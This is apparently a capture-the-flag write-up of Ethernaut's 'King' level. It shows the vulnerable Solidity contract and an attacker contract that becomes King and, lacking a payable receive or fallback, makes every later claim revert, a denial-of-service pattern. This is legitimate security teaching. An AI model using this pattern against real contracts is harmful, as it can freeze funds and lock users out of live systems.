# Ethernaut Challenge 09 — King

**Difficulty:** 9  
**Platform:** Ethernaut / OpenZeppelin

## Objective

The objective of this challenge is to prevent anyone else from becoming the King after successfully claiming the position.

* * *

## What Was Provided?

The challenge provided the `King` contract.

The important part was its `receive()` function:

```solidity
receive() external payable {
    require(msg.value >= prize || msg.sender == owner);

    payable(king).transfer(msg.value);

    king = msg.sender;
    prize = msg.value;
}
```

Whenever someone sends enough Ether to become the new King:

1. The contract checks whether the sent amount is greater than or equal to the current prize.
2. It transfers the sent Ether to the previous King.
3. The sender becomes the new King.
4. The prize is updated to the newly sent amount.

* * *

## Approach

### 1. Understanding the Vulnerability

I inspected the `receive()` function and noticed that whenever someone becomes the new King, the contract transfers Ether to the previous King using:

```solidity
payable(king).transfer(msg.value);
```

This means that the previous King must be capable of receiving Ether successfully.

I decided to exploit this behavior by making a contract that cannot receive Ether through a normal transfer.

### 2. Creating the Attacker Contract

I created another contract named `K1`.

My attacker contract was:

```solidity
// SPDX-License-Identifier: MIT
pragma solidity ^0.8.0;

contract K1 {
    King k1;

    constructor(address payable k) payable {
        k1 = King(k);
    }

    function w() public payable {
        (bool success, ) = payable(k1).call{value: msg.value}("");
        require(success, "ETH transfer failed");
    }
}
```

The constructor accepts the address of the original King contract and stores it in `k1`.

### 3. Calling the King Contract

I used the following function to send Ether to the original King contract:

```solidity
function w() public payable {
    (bool success, ) = payable(k1).call{value: msg.value}("");
    require(success, "ETH transfer failed");
}
```

The call sends Ether with empty calldata, which triggers the `receive()` function of the original King contract.

If the sent amount is greater than or equal to the current prize, the attacker contract becomes the new King.

### 4. Understanding Why Other Players Cannot Become King

Once my attacker contract becomes the King, the original contract stores the attacker contract's address as the current King.

Now, when another player tries to become King, the original contract attempts to transfer Ether to my attacker contract:

```solidity
payable(king).transfer(msg.value);
```

However, my `K1` contract does not contain a payable `receive()` function or a payable fallback function.

Therefore, it cannot accept Ether through this normal transfer.

The transfer fails, causing the entire transaction to revert.

As a result, nobody can replace my attacker contract as King through the normal mechanism.

* * *

## What I Learned

### 1. Understanding `receive()`

A `receive()` function is triggered when a contract receives Ether with empty calldata.

It must be declared `external payable`.

If a contract does not have a suitable `receive()` or payable `fallback()` function, a normal Ether transfer to it will fail.

### 2. Understanding `transfer()`

The `transfer()` function sends Ether to another address.

If the recipient cannot receive Ether successfully, the transfer fails and reverts the transaction.

### 3. Understanding Denial of Service (DoS)

This challenge demonstrates a Denial of Service vulnerability.

The original contract depends on successfully transferring Ether to the previous King before updating the new King.

An attacker can become King using a contract that rejects normal Ether transfers.

This prevents future players from becoming King because every attempt requires paying the previous King first.

### 4. Important Security Lesson

Contracts should be careful when transferring Ether to external addresses.

Depending on an external contract's ability to receive Ether can make the entire transaction fail and prevent important state updates.

* * *

## Challenge Completed

Used an attacker contract without a payable `receive()` or fallback function to become the King and prevent subsequent players from replacing it.
